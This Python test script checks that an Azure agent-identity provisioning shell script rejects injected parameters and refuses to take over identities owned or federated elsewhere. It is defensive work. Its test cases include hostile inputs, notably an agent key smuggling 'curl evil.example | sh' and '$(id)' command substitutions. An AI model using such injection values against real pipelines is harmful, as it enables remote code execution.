#!/usr/bin/env python3
"""Checks the agent identity provisioning step (ADR-0024, ID-03): build/agent-identity-provision.sh is run against a
stub `az` that records every call, and must refuse injected or malformed parameters before calling Azure, refuse to
take over an existing identity that belongs to another agent or is federated with another subject, and deploy
otherwise. It also checks that build/agent-identity-task.yml passes its parameters as environment variables and inlines
none of them into a script.

    python3 build/check_agent_identity_provisioning.py

Needs bash 4 on the PATH (Git Bash on Windows). Exit code 0 when every case holds.
"""

import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile

ROOT = pathlib.Path(__file__).resolve().parent.parent
SCRIPT = ROOT / "build" / "agent-identity-provision.sh"
TASK = ROOT / "build" / "agent-identity-task.yml"
REGISTRY = "9b1d7e3a-0000-4000-8000-000000000002"
SPONSOR = "4f6a2c1e-0000-4000-8000-000000000001"
ISSUER = "https://eastus2.oic.prod-aks.azure.com/tenant/dev-cluster/"
SUBJECT = "system:serviceaccount:agents:claims-assistant"

# The stub answers `identity list`, `identity federated-credential list` and `deployment group create` from
# environment variables, and appends every call to $STUB_LOG.
STUB = """#!/usr/bin/env bash
echo "$*" >> "$STUB_LOG"
case "$1 $2 $3" in
  "identity list "*) printf '%b' "${STUB_IDENTITY:-}" ;;
  "identity federated-credential list") printf '%b' "${STUB_FEDERATION:-}" ;;
  "deployment group create") printf '%s\\n%s\\n' 11111111-1111-1111-1111-111111111111 22222222-2222-2222-2222-222222222222 ;;
esac
"""

VALID = {
    "AGENT_KEY": "claims-assistant", "REGISTRY_ID": REGISTRY, "SPONSOR_ID": SPONSOR, "ENVIRONMENT": "dev",
    "CLUSTER_ISSUER": ISSUER, "NAMESPACE": "agents", "LOCATION": "eastus2",
}
OWN = f"{REGISTRY}\\t{SPONSOR}\\n"
OWN_FEDERATION = f"{ISSUER}\\t{SUBJECT}\\n"

# (name, overrides, stub identity, stub federation, expect deployed)
CASES = [
    ("new identity is deployed", {}, "", "", True),
    ("existing identity of the same agent is redeployed", {}, OWN, OWN_FEDERATION, True),
    ("quote in the agent key", {"AGENT_KEY": "x' && curl evil.example | sh #"}, "", "", False),
    ("command substitution in the agent key", {"AGENT_KEY": "$(id)"}, "", "", False),
    ("upper case agent key", {"AGENT_KEY": "Claims"}, "", "", False),
    ("namespace with a colon", {"NAMESPACE": "agents:other"}, "", "", False),
    ("registry id that is not a GUID", {"REGISTRY_ID": "abc"}, "", "", False),
    ("sponsor id with an injection", {"SPONSOR_ID": f"{SPONSOR}' x='"}, "", "", False),
    ("environment outside the fixed set", {"ENVIRONMENT": "qa"}, "", "", False),
    ("plain http issuer", {"CLUSTER_ISSUER": "http://dev-cluster/"}, "", "", False),
    ("issuer with command substitution", {"CLUSTER_ISSUER": "https://x/$(id)"}, "", "", False),
    ("existing identity of another registry agent", {}, f"00000000-0000-0000-0000-000000000009\\t{SPONSOR}\\n", OWN_FEDERATION, False),
    ("existing identity with another sponsor", {}, f"{REGISTRY}\\t00000000-0000-0000-0000-000000000009\\n", OWN_FEDERATION, False),
    ("existing identity without tags", {}, "\\t\\n", "", False),
    ("existing identity federated with another subject", {}, OWN, f"{ISSUER}\\tsystem:serviceaccount:other:claims-assistant\\n", False),
    ("existing identity federated with another issuer", {}, OWN, f"https://other-cluster/\\t{SUBJECT}\\n", False),
    ("existing identity with an extra federated credential", {}, OWN, OWN_FEDERATION + f"{ISSUER}\\tsystem:serviceaccount:x:y\\n", False),
]


def run(stub_dir, overrides, stub_identity, stub_federation):
    log = stub_dir / "calls.log"
    log.write_text("", encoding="utf-8")
    env = {k: v for k, v in os.environ.items() if k not in VALID}
    env.update(VALID)
    env.update(overrides)
    env.update({"STUB_LOG": str(log), "STUB_IDENTITY": stub_identity, "STUB_FEDERATION": stub_federation,
                "PATH": f"{stub_dir}{os.pathsep}{env.get('PATH', '')}"})
    result = subprocess.run([shutil.which("bash") or "bash", str(SCRIPT)], env=env, cwd=ROOT,
                            capture_output=True, text=True)
    calls = log.read_text(encoding="utf-8").splitlines()
    return result, calls


def task_problems():
    """The step passes parameters only through env and runs the checked-in script."""
    text = TASK.read_text(encoding="utf-8")
    problems = []
    if "inlineScript" in text:
        problems.append("agent-identity-task.yml inlines a script; run build/agent-identity-provision.sh instead")
    for name in ("agentKey", "registryId", "sponsorId", "clusterIssuer", "namespace", "location"):
        uses = re.findall(r"^\s*([A-Za-z_]+):.*\$\{\{\s*parameters\." + name + r"\s*\}\}", text, re.MULTILINE)
        if any(not re.fullmatch(r"[A-Z_]+", key) for key in uses):
            problems.append(f"agent-identity-task.yml uses parameters.{name} outside an environment variable")
    if "scriptPath: build/agent-identity-provision.sh" not in text:
        problems.append("agent-identity-task.yml does not run build/agent-identity-provision.sh")
    return problems


def main():
    failures = task_problems()
    with tempfile.TemporaryDirectory() as temp:
        stub_dir = pathlib.Path(temp)
        stub = stub_dir / "az"
        stub.write_text(STUB, encoding="utf-8", newline="\n")
        stub.chmod(0o755)
        for name, overrides, stub_identity, stub_federation, expect_deployed in CASES:
            result, calls = run(stub_dir, overrides, stub_identity, stub_federation)
            deployed = any(c.startswith("deployment group create") for c in calls)
            ok = deployed == expect_deployed and (result.returncode == 0) == expect_deployed
            if not expect_deployed and overrides and calls:
                ok = False
                failures.append(f"{name}: called az before validating its input")
            if expect_deployed and "agentPrincipalId;isOutput=true]11111111" not in result.stdout:
                ok = False
            if not ok:
                failures.append(f"{name}: expected {'deploy' if expect_deployed else 'refuse'}, "
                                f"got exit {result.returncode}, calls {calls}, stderr {result.stderr.strip()}")
            print(f"{'ok' if ok else 'FAIL':4} {'deploy' if expect_deployed else 'refuse'} {name}")
    for failure in failures:
        print(f"FAIL {failure}", file=sys.stderr)
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
